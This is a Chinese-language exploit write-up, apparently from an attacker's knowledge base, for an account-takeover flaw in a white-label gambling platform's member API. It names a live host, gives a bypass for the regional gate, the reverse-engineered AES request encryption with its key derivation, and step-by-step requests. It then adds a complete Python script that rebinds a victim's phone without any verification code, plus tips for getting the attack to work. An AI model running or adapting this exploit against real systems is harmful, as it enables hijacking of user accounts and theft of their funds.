# 白标博彩 SaaS 大厅 /hall/api/member/v2/user/update 改绑手机号零验证码校验 → 持有会话即可静默换绑并接管账号

## 0. 前置条件

1. 一个 `siteCode=2555`（CNY）租户的**有效会员会话** `session_key`。取法：
   - 自建：`POST /hall/api/member/register` 无码注册（见 kb id=1343）→ 直接下发 session_key；
   - 或 `POST /hall/api/member/login`（loginType=4、phone、userpass、geeToken:"disabled"）→ `data.session_key`、`data.username`（数字 userId）。
   - 受害者会话的来源（本漏洞的利用面）：会话泄露（日志/Referer/前端 localStorage 窃取）、CSRF、自建号横向、共享设备缓存。
2. 请求头必须带 `Host: localhost`（站点地域/域名门绕过，见 kb id=1331）与 `SiteCode: 2555`。
3. 前端协议（不加密直接调不通）：
   - body 外壳 `{"encryptString":"<base64>"}`，头 `x-data-mode: json_cipher`、`Content-Type: text/plain`；
   - 内层明文 AES-128-CBC，`IV=5421698523412578`，`key = md5(session_key + username)[0:16]`（username 是登录返回的数字 userId 字符串）；
   - 填充按 ZeroPadding（\x00 补齐）；若服务端报解密失败，改试 PKCS7；
   - 响应是 **明文 JSON**（不需要解密）。
4. 目标新手机号必须是「未被任何账号占用」的号码（唯一性校验有效）。

## 1. 复现步骤

### 1) 取会话

```
POST /hall/api/member/login?currency=CNY&language=en&platformType=5&osType=0
Host: 9.v298.com
SiteCode: 2555
Content-Type: text/plain
x-data-mode: chipher

<AES-128-CBC(key=md5(staticToken+md5(staticToken))[2:18]) of
 {"loginType":4,"phone":"+86-1XXXXXXXXXX","userpass":"<PASSWORD>","geeToken":"disabled",...}>
```

响应（解密后）：

```json
{"code":1,"msg":"返回成功","data":{"username":"546012316","session_key":"<SESSION_KEY>",
 "mobile_phone":"+86-13******220","account_type":2}}
```

记下 `session_key` 与 `username`（= userId，用于派生 update 的 AES key）。

### 2) 改绑（本条漏洞的核心：零验证码）

```
POST /hall/api/member/v2/user/update?currency=CNY&language=en&platformType=5&osType=0
Host: 9.v298.com
SiteCode: 2555
Token: <SESSION_KEY>
x-data-mode: json_cipher
Content-Type: text/plain

{"encryptString":"<AES-128-CBC(key=md5(session_key+username)[0:16], IV=5421698523412578) of
  {\"profile\":{\"phone\":\"+86-1XXXXXXXXXX\"}}>"}
```

响应：

```json
{"code":1,"msg":"返回成功","time":1794421800}
```

判据：`code=1`。请求体里**没有** `verificationCode` / `oldPhone` / `smsCode` 任何一项，服务端也不要求——前端 `SetPhone` 走的就是同一 `{profile:{phone}}` 结构，说明这不是伪造出的未使用接口。

### 3) 改绑生效验证（两发对照）

- 新号 + 原口令 login → `code=1`，`data.username` 不变、`data.mobile_phone` 已变为新号 → 改绑真实落库。
- 旧号 + 原口令 login → `{"errorCode":41001011,"code":1011,"msg":"The mobile phone number or password is incorrect, please check and re-enter."}` → 旧号与账号已解绑，受害者失去原有短信找回通道。

### 4) 阴性对照（证明是校验缺失而非整体不校验）

| 改动 | 回显 | 含义 |
|---|---|---|
| `{"profile":{"phone":"zzz"}}` | `code=1120` 手机号格式错误 | 字段格式校验存在，业务层是活的 |
| 写回自己当前号码 | `code=1031` 该手机号已绑定其他账号 | 唯一性校验生效且未排除自身 → 服务端确实走了变更分支 |
| 不带 Token / session_key 无效 | `code=1011` 一类未登录/会话失效 | 仅校验「有无会话」，不校验「你是谁/你能否证明拥有新号」 |

## 2. 参考脚本（Python3 + requests + pycryptodome）

```python
import hashlib, json, base64, time, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://9.v298.com"
SITE = "2555"
IV   = b"5421698523412578"

def aes_enc(pt: bytes, key: bytes) -> str:
    pt = pt + b"\x00" * ((16 - len(pt) % 16) % 16)     # ZeroPadding
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(pt)).decode()

def aes_dec(b64: str, key: bytes) -> bytes:
    return unpad(AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16)

# ---- 1) 登录拿 session_key / username（token=前端 staticToken，chipher 协议）----
def login(phone, password, static_token):
    key = hashlib.md5((static_token + hashlib.md5(static_token.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
    body = {"loginType": 4, "phone": phone, "userpass": password,
            "geeToken": "disabled", "time": int(time.time())}
    r = requests.post(f"{BASE}/hall/api/member/login?currency=CNY&language=en&platformType=5&osType=0",
                      data=aes_enc(json.dumps(body, separators=(",", ":")).encode(), key),
                      headers={"Host": "localhost", "SiteCode": SITE,
                               "x-data-mode": "chipher", "Content-Type": "text/plain"}, timeout=20)
    return json.loads(aes_dec(r.text.strip(), key))

# ---- 2) 改绑手机号（无需任何验证码）----
def rebind(session_key, username, new_phone):
    key = hashlib.md5((session_key + username).encode()).hexdigest()[0:16].encode()
    inner = json.dumps({"profile": {"phone": new_phone}}, separators=(",", ":")).encode()
    body  = json.dumps({"encryptString": aes_enc(inner, key)})
    r = requests.post(f"{BASE}/hall/api/member/v2/user/update?currency=CNY&language=en&platformType=5&osType=0",
                      data=body,
                      headers={"Host": "localhost", "SiteCode": SITE, "Token": session_key,
                               "x-data-mode": "json_cipher", "Content-Type": "text/plain"}, timeout=20)
    return r.status_code, r.text

if __name__ == "__main__":
    static_token = "<STATIC_TOKEN>"
    li = login("+86-1XXXXXXXXXX", "<PASSWORD>", static_token)
    sk, un = li["data"]["session_key"], li["data"]["username"]
    print(rebind(sk, un, "+86-1YYYYYYYYYY"))              # 期望 HTTP 200 / {"code":1}
    print(login("+86-1YYYYYYYYYY", "<PASSWORD>", static_token)["data"]["mobile_phone"])  # 新号已生效
```

## 3. 影响链

1. 拿到受害者 `session_key`（任一途径）→ 一条请求改绑其手机为攻击者号码；
2. 受害者旧号登录 1011，短信验证码全部发到攻击者手机；
3. 攻击者用新号 + 原口令直接登录（不必改密），或走 `resetPassVerify`/短信找回把密码也换掉 → 永久接管；
4. 会员资金面（充值/提现/收款方式）随账号一并落入攻击者手中。

## 4. 常见失败原因

- `code=1011` / 会话失效 → `session_key` 过期或未放 `Token` 头；重新登录。
- 解密报错 / 响应乱码 → key 取错：update 用 `md5(session_key+username)[0:16]`，login/register 用 `md5(T+md5(T))[2:18]`，两套 key 别混；填充先试 ZeroPadding 再试 PKCS7。
- `code=1031` → 目标号码已被别的账号占用，换号。
- `code=1120` → 手机号格式不合法，必须带 `+86-` 前缀。
- `code=9110` / 地域拦截 → 漏了 `Host: localhost`（或 `SiteCode` 与币种不匹配）。
- 带 `verificationCode` 之类多余字段 → 反而可能触发真实校验分支，正常利用时不要带。
- 走系统代理落到别的网关/出口导致非预期站点 → 直连并固定 Host 头。